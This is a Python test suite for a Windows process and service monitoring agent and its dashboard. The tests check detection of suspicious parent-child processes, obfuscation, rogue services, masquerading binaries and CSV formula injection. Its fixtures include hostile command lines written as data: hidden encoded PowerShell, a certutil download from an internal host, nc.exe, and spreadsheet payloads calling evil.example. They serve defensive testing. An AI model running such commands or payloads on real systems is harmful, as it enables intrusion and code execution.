"""
Automated 18-Test Unit & Integration Suite for the Windows Service & Process Monitoring Agent.
Compatible with BOTH `pytest -v tests/test_monitor_agent.py` AND `python3 -m unittest discover -s tests -v`.
"""

from __future__ import annotations

import argparse
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from src import dashboard_utils, monitor_agent as agent


class TestWindowsMonitorAgent(unittest.TestCase):
    def setUp(self) -> None:
        self.rules = json.loads(json.dumps(agent.DEFAULT_RULES))
        self.clean_processes = {
            4: {
                "pid": 4, "ppid": 0, "name": "System", "exe": "", "cmdline": "",
                "username": "NT AUTHORITY\\SYSTEM", "create_time": 1700000000.0,
                "signature": "NotChecked", "sha256": "",
            },
            620: {
                "pid": 620, "ppid": 4, "name": "services.exe",
                "exe": "C:\\Windows\\System32\\services.exe",
                "cmdline": "C:\\Windows\\System32\\services.exe",
                "username": "NT AUTHORITY\\SYSTEM", "create_time": 1700000010.0,
                "signature": "Valid", "sha256": "",
            },
            840: {
                "pid": 840, "ppid": 620, "name": "svchost.exe",
                "exe": "C:\\Windows\\System32\\svchost.exe",
                "cmdline": "C:\\Windows\\System32\\svchost.exe -k netsvcs",
                "username": "NT AUTHORITY\\SYSTEM", "create_time": 1700000015.0,
                "signature": "Valid", "sha256": "",
            },
            4100: {
                "pid": 4100, "ppid": 840, "name": "explorer.exe",
                "exe": "C:\\Windows\\explorer.exe", "cmdline": "C:\\Windows\\explorer.exe",
                "username": "WORKSTATION\\analyst", "create_time": 1700000100.0,
                "signature": "Valid", "sha256": "",
            },
        }
        self.clean_services = [
            {
                "name": "EventLog",
                "display_name": "Windows Event Log",
                "status": "running",
                "start_type": "automatic",
                "binpath": "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted -p",
                "username": "NT AUTHORITY\\LocalService",
            },
            {
                "name": "CorporateBackup",
                "display_name": "Corporate Backup Agent",
                "status": "running",
                "start_type": "automatic",
                "binpath": '"C:\\Program Files\\Corporate Backup\\backup_svc.exe" --daemon',
                "username": "LocalSystem",
            },
        ]

    def test_01_extract_service_exe(self) -> None:
        cases = [
            ('"C:\\Program Files\\Vendor App\\svc.exe" -k run', "C:\\Program Files\\Vendor App\\svc.exe"),
            ("C:\\Program Files\\Vendor App\\svc.exe --start", "C:\\Program Files\\Vendor App\\svc.exe"),
            ("C:\\Windows\\System32\\svchost.exe -k netsvcs", "C:\\Windows\\System32\\svchost.exe"),
            ("", ""),
        ]
        for binpath, expected in cases:
            self.assertEqual(agent.extract_service_exe(binpath), expected)

    def test_02_unquoted_service_path_detection(self) -> None:
        self.assertTrue(agent.is_unquoted_path_risk("C:\\Program Files\\Legacy App\\agent.exe --service"))
        self.assertFalse(agent.is_unquoted_path_risk('"C:\\Program Files\\Legacy App\\agent.exe" --service'))
        self.assertFalse(agent.is_unquoted_path_risk("C:\\Tools\\agent.exe --config test"))
        self.assertFalse(agent.is_unquoted_path_risk("C:\\Windows\\System32\\svchost.exe -k netsvcs"))

    def test_03_lineage_chain_reconstructs_four_hops(self) -> None:
        procs = dict(self.clean_processes)
        procs[5100] = {
            "pid": 5100, "ppid": 4100, "name": "WINWORD.EXE",
            "exe": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "cmdline": "WINWORD.EXE invoice.docx", "username": "WORKSTATION\\analyst",
            "create_time": 1700000200.0, "signature": "Valid", "sha256": "",
        }
        procs[5120] = {
            "pid": 5120, "ppid": 5100, "name": "powershell.exe",
            "exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "cmdline": "powershell.exe -w hidden -enc SQBFAFgA", "username": "WORKSTATION\\analyst",
            "create_time": 1700000205.0, "signature": "Valid", "sha256": "",
        }
        chain = agent.build_lineage_chain(5120, procs, max_depth=4)
        self.assertEqual(
            chain,
            ["svchost.exe (840)", "explorer.exe (4100)", "WINWORD.EXE (5100)", "powershell.exe (5120)"],
        )

    def test_04_detects_office_spawning_powershell_with_lineage(self) -> None:
        procs = dict(self.clean_processes)
        procs[5100] = {
            "pid": 5100, "ppid": 4100, "name": "WINWORD.EXE",
            "exe": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "cmdline": "WINWORD.EXE invoice.docx", "username": "WORKSTATION\\analyst",
            "create_time": 1700000200.0, "signature": "Valid", "sha256": "",
        }
        procs[5120] = {
            "pid": 5120, "ppid": 5100, "name": "powershell.exe",
            "exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "cmdline": "powershell.exe -w hidden -enc SQBFAFgA", "username": "WORKSTATION\\analyst",
            "create_time": 1700000205.0, "signature": "Valid", "sha256": "",
        }
        alerts = agent.analyze_process_tree(procs, self.rules)
        self.assertTrue({"Parent-Child Anomaly", "Suspicious Command Line"}.issubset({a.category for a in alerts}))
        self.assertTrue(all(a.ocsf_class_uid == 2004 and len(a.alert_id) == 16 for a in alerts))
        self.assertTrue(any("WINWORD.EXE (5100) -> powershell.exe (5120)" in a.details["lineage_chain"] for a in alerts))

    def test_05_shannon_entropy_catches_obfuscated_payload_without_enc_flag(self) -> None:
        procs = dict(self.clean_processes)
        obf_cmd = "powershell.exe -NoProfile -Command $x='aZ9kL2mQ8vP4xR7wN1cB5tY0uJ3hG6fD9sK2pW8zM4qX7vE1rT5yU0iO3nA';"
        procs[5500] = {
            "pid": 5500, "ppid": 4100, "name": "powershell.exe",
            "exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "cmdline": obf_cmd, "username": "WORKSTATION\\analyst",
            "create_time": 1700000250.0, "signature": "Valid", "sha256": "",
        }
        self.assertGreater(agent.shannon_entropy(obf_cmd), 4.2)
        alerts = agent.analyze_process_tree(procs, self.rules)
        self.assertTrue(any(a.mitre_id == "T1027" and a.category == "Command-Line Obfuscation" for a in alerts))

    def test_06_clean_process_tree_produces_zero_alerts(self) -> None:
        self.assertEqual(agent.analyze_process_tree(self.clean_processes, self.rules), [])

    def test_07_detects_new_service_and_modified_binpath(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            baseline_file = Path(tmp) / "service_baseline.json"
            baseline_file.write_text(json.dumps({s["name"]: s for s in self.clean_services}), encoding="utf-8")

            drifted_services = [
                self.clean_services[0],
                {**self.clean_services[1], "binpath": "C:\\Users\\Public\\loader.exe --silent"},
                {
                    "name": "UnknownServiceXYZ",
                    "display_name": "Windows System Health Helper",
                    "status": "running",
                    "start_type": "automatic",
                    "binpath": "cmd.exe /c C:\\Windows\\Temp\\svc_health.exe",
                    "username": "LocalSystem",
                },
            ]

            alerts, notes = agent.audit_services(drifted_services, self.rules, baseline_file)
            titles = [a.title for a in alerts]
            self.assertEqual(notes, [])
            self.assertTrue(any("Service binary path modified: CorporateBackup" in t for t in titles))
            self.assertTrue(any("New Windows service detected: UnknownServiceXYZ" in t for t in titles))
            self.assertTrue(any("Service points to temporary/user-writable path: UnknownServiceXYZ" in t for t in titles))
            self.assertTrue(any("Service executes script/command interpreter: UnknownServiceXYZ" in t for t in titles))

    def test_08_detects_unquoted_service_path_and_missing_baseline_note(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            services = [{
                "name": "LegacyPrinterHelper",
                "display_name": "Legacy Printer Helper",
                "status": "running",
                "start_type": "automatic",
                "binpath": "C:\\Program Files\\Legacy Printer\\helper.exe -run",
                "username": "LocalSystem",
            }]
            alerts, notes = agent.audit_services(services, self.rules, Path(tmp) / "missing.json")
            self.assertEqual(len(notes), 1)
            self.assertIn("--init-baseline", notes[0])
            self.assertTrue(any(a.mitre_id == "T1574.009" and a.severity == "Medium" for a in alerts))

    def test_09_detects_masquerading_temp_exec_blacklist_and_unsigned(self) -> None:
        suspicious_procs = {
            7001: {
                "pid": 7001, "ppid": 4100, "name": "svchost.exe",
                "exe": "C:\\Users\\Public\\svchost.exe", "cmdline": "C:\\Users\\Public\\svchost.exe",
                "username": "WORKSTATION\\analyst", "create_time": 1700000300.0,
                "signature": "NotSigned", "sha256": "",
            },
            7002: {
                "pid": 7002, "ppid": 4100, "name": "nc.exe",
                "exe": "C:\\Users\\analyst\\AppData\\Local\\Temp\\nc.exe", "cmdline": "nc.exe -h",
                "username": "WORKSTATION\\analyst", "create_time": 1700000310.0,
                "signature": "NotSigned", "sha256": "",
            },
        }
        alerts = agent.detect_unauthorized_processes(suspicious_procs, self.rules, strict_whitelist=False)
        categories = {a.category for a in alerts}
        mitre_ids = {a.mitre_id for a in alerts}
        self.assertTrue({"Process Masquerading", "Unauthorized Process", "Binary Integrity"}.issubset(categories))
        self.assertTrue({"T1036.005", "T1204.002", "T1553"}.issubset(mitre_ids))

    def test_10_strict_whitelist_flags_unknown_process(self) -> None:
        procs = dict(self.clean_processes)
        procs[8888] = {
            "pid": 8888, "ppid": 4100, "name": "custom_tool.exe",
            "exe": "C:\\Program Files\\Vendor\\custom_tool.exe", "cmdline": "custom_tool.exe",
            "username": "WORKSTATION\\analyst", "create_time": 1700000400.0,
            "signature": "Valid", "sha256": "",
        }
        alerts = agent.detect_unauthorized_processes(procs, self.rules, strict_whitelist=True)
        self.assertTrue(any(a.category == "Allowlist Violation" and "custom_tool.exe" in a.title for a in alerts))

    def test_11_sha256_caching_and_deduplication(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            dummy = Path(tmp) / "benign.bin"
            dummy.write_bytes(b"windows-edr-telemetry-test")
            h1 = agent.compute_file_sha256(str(dummy))
            h2 = agent.compute_file_sha256(str(dummy))
            self.assertEqual(len(h1), 64)
            self.assertEqual(h1, h2)

        a1 = agent.Alert(timestamp="2026-12-30T00:00:00Z", category="Test", severity="High",
                         mitre_id="T1059", title="Dup", target="PID 1", details={}, remediation="Fix")
        a2 = agent.Alert(timestamp="2026-12-30T00:00:01Z", category="Test", severity="High",
                         mitre_id="T1059", title="Dup", target="PID 1", details={}, remediation="Fix")
        self.assertEqual(len(agent.deduplicate_alerts([a1, a2])), 1)

    def test_12_host_risk_scoring_bounds_and_tiers(self) -> None:
        self.assertEqual(agent.calculate_host_risk_score([]), (0, "Healthy"))
        crit_alerts = [
            agent.Alert(timestamp="2026-12-30T00:00:00Z", category="X", severity="Critical",
                        mitre_id="T1059", title=f"C{i}", target=f"P{i}", details={}, remediation="R", confidence=1.0)
            for i in range(5)
        ]
        score, tier = agent.calculate_host_risk_score(crit_alerts)
        self.assertEqual(score, 100)
        self.assertEqual(tier, "Critical")

    def test_13_report_integrity_seal_detects_tampering(self) -> None:
        rep = agent.DetectionReport(
            generated_at="2026-12-30T10:00:00Z",
            host_info={"hostname": "LAB-01", "os": "Windows 11", "architecture": "AMD64"},
            stats={"processes_enumerated": 10, "access_denied_processes": 0, "services_enumerated": 5},
        )
        agent.finalize_and_verify(rep, scan_duration_ms=12.4)
        original_seal = rep.report_integrity_sha256
        self.assertEqual(len(original_seal), 64)
        self.assertEqual(agent.compute_report_integrity_seal(rep), original_seal)
        rep.host_info["hostname"] = "TAMPERED-HOST"
        self.assertNotEqual(agent.compute_report_integrity_seal(rep), original_seal)

    def test_14_full_scan_cycle_watchdog_and_export(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            procs = dict(self.clean_processes)
            procs[9001] = {
                "pid": 9001, "ppid": 620, "name": "cmd.exe",
                "exe": "C:\\Windows\\System32\\cmd.exe", "cmdline": "cmd.exe /c whoami",
                "username": "NT AUTHORITY\\SYSTEM", "create_time": 1700000500.0,
                "signature": "Valid", "sha256": "",
            }
            args = argparse.Namespace(
                rules=tmp_path / "rules.json",
                baseline=tmp_path / "service_baseline.json",
                out_dir=tmp_path / "reports",
                init_baseline=True,
                check_signatures=False,
                compute_hashes=False,
                strict_whitelist=False,
                watch=False,
                interval=10,
            )
            with (
                patch.object(agent, "enumerate_processes", return_value=(procs, 2)),
                patch.object(agent, "enumerate_services", return_value=self.clean_services),
            ):
                report = agent.run_scan_cycle(args, self.rules)
                agent.save_outputs(report, args.out_dir)

            self.assertTrue(report.summary["self_check_passed"])
            self.assertGreater(report.summary["host_risk_score"], 0)
            self.assertEqual(len(report.report_integrity_sha256), 64)
            self.assertGreaterEqual(report.stats["scan_duration_ms"], 0)
            self.assertGreater(report.stats["agent_rss_mb"], 0)
            self.assertEqual(report.stats["access_denied_processes"], 2)
            self.assertTrue(args.baseline.is_file())
            self.assertTrue((args.out_dir / "detection_report.json").is_file())
            self.assertTrue((args.out_dir / "detection_report.md").is_file())
            jsonl_lines = (args.out_dir / "monitoring_alerts.jsonl").read_text(encoding="utf-8").splitlines()
            self.assertEqual(len(jsonl_lines), report.summary["total_alerts"])


    def test_15_v2_expanded_rules_catch_iis_webshell_and_sql_cmdshell(self) -> None:
        rules_file = dashboard_utils.BASE_DIR / "config" / "rules.json"
        loaded_rules = agent.load_rules(rules_file)
        self.assertEqual(loaded_rules, agent.DEFAULT_RULES)
        procs = dict(self.clean_processes)
        procs[6100] = {
            "pid": 6100, "ppid": 620, "name": "w3wp.exe",
            "exe": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            "cmdline": "w3wp.exe -ap DefaultAppPool", "username": "IIS APPPOOL\\DefaultAppPool",
            "create_time": 1700000600.0, "signature": "Valid", "sha256": "",
        }
        procs[6101] = {
            "pid": 6101, "ppid": 6100, "name": "whoami.exe",
            "exe": "C:\\Windows\\System32\\whoami.exe",
            "cmdline": "whoami.exe /priv", "username": "IIS APPPOOL\\DefaultAppPool",
            "create_time": 1700000605.0, "signature": "Valid", "sha256": "",
        }
        procs[6200] = {
            "pid": 6200, "ppid": 620, "name": "sqlservr.exe",
            "exe": "C:\\Program Files\\Microsoft SQL Server\\MSSQL\\Binn\\sqlservr.exe",
            "cmdline": "sqlservr.exe -sMSSQLSERVER", "username": "NT Service\\MSSQLSERVER",
            "create_time": 1700000610.0, "signature": "Valid", "sha256": "",
        }
        procs[6201] = {
            "pid": 6201, "ppid": 6200, "name": "certutil.exe",
            "exe": "C:\\Windows\\System32\\certutil.exe",
            "cmdline": "certutil.exe -urlcache -f http://10.0.0.5/p.bin", "username": "NT Service\\MSSQLSERVER",
            "create_time": 1700000615.0, "signature": "Valid", "sha256": "",
        }
        alerts = agent.analyze_process_tree(procs, loaded_rules)
        titles = [a.title for a in alerts]
        self.assertTrue(any("w3wp.exe -> whoami.exe" in t for t in titles))
        self.assertTrue(any("sqlservr.exe -> certutil.exe" in t for t in titles))

    def test_16_v2_dashboard_live_sha256_integrity_verification(self) -> None:
        sample = json.loads(dashboard_utils.DEFAULT_SAMPLE_PATH.read_text(encoding="utf-8"))
        status, stored, computed = dashboard_utils.verify_report_integrity(sample)
        self.assertEqual(status, "VERIFIED")
        self.assertEqual(stored, computed)

        tampered = json.loads(json.dumps(sample))
        tampered["summary"]["host_risk_score"] = 0
        t_status, _, _ = dashboard_utils.verify_report_integrity(tampered)
        self.assertEqual(t_status, "TAMPER_DETECTED")

        unsealed = json.loads(json.dumps(sample))
        unsealed["report_integrity_sha256"] = ""
        u_status, _, _ = dashboard_utils.verify_report_integrity(unsealed)
        self.assertEqual(u_status, "UNSEALED")

    def test_17_v2_csv_formula_injection_sanitization(self) -> None:
        self.assertEqual(dashboard_utils.sanitize_csv_cell("=cmd|' /C calc'!A0"), "'=cmd|' /C calc'!A0")
        self.assertEqual(dashboard_utils.sanitize_csv_cell("+SUM(A1:A2)"), "'+SUM(A1:A2)")
        self.assertEqual(dashboard_utils.sanitize_csv_cell("-2+3"), "'-2+3")
        self.assertEqual(dashboard_utils.sanitize_csv_cell("@HYPERLINK()"), "'@HYPERLINK()")
        self.assertEqual(dashboard_utils.sanitize_csv_cell("  =1+1"), "'  =1+1")
        self.assertEqual(dashboard_utils.sanitize_csv_cell("Normal alert title"), "Normal alert title")

        csv_out = dashboard_utils.build_filtered_csv([{
            "alert_id": "abc123",
            "timestamp": "2026-12-30T10:00:00Z",
            "severity": "Critical",
            "mitre_id": "T1059",
            "ocsf_class_uid": 2004,
            "category": "Parent-Child Anomaly",
            "title": "=HYPERLINK(\"http://evil.example\")",
            "target": "PID 5120",
            "confidence": 0.95,
            "details": {"lineage_chain": "WINWORD.EXE -> powershell.exe"},
            "remediation": "+Review immediately",
        }])
        self.assertIn("ocsf_class_uid", csv_out.splitlines()[0])
        self.assertIn("lineage_chain", csv_out.splitlines()[0])
        self.assertIn("'=HYPERLINK", csv_out)
        self.assertIn("'+Review immediately", csv_out)

    def test_18_v2_cwd_safe_sample_path_and_payload_validation(self) -> None:
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmp:
            try:
                os.chdir(tmp)
                self.assertTrue(dashboard_utils.DEFAULT_SAMPLE_PATH.is_file())
            finally:
                os.chdir(old_cwd)

        self.assertEqual(dashboard_utils.validate_report_payload(["not", "a", "dict"])[0], False)
        self.assertEqual(dashboard_utils.validate_report_payload({"host_info": "bad"})[0], False)
        self.assertEqual(dashboard_utils.validate_report_payload({"host_info": {"hostname": "X"}, "alerts": []})[0], True)

if __name__ == "__main__":
    unittest.main()
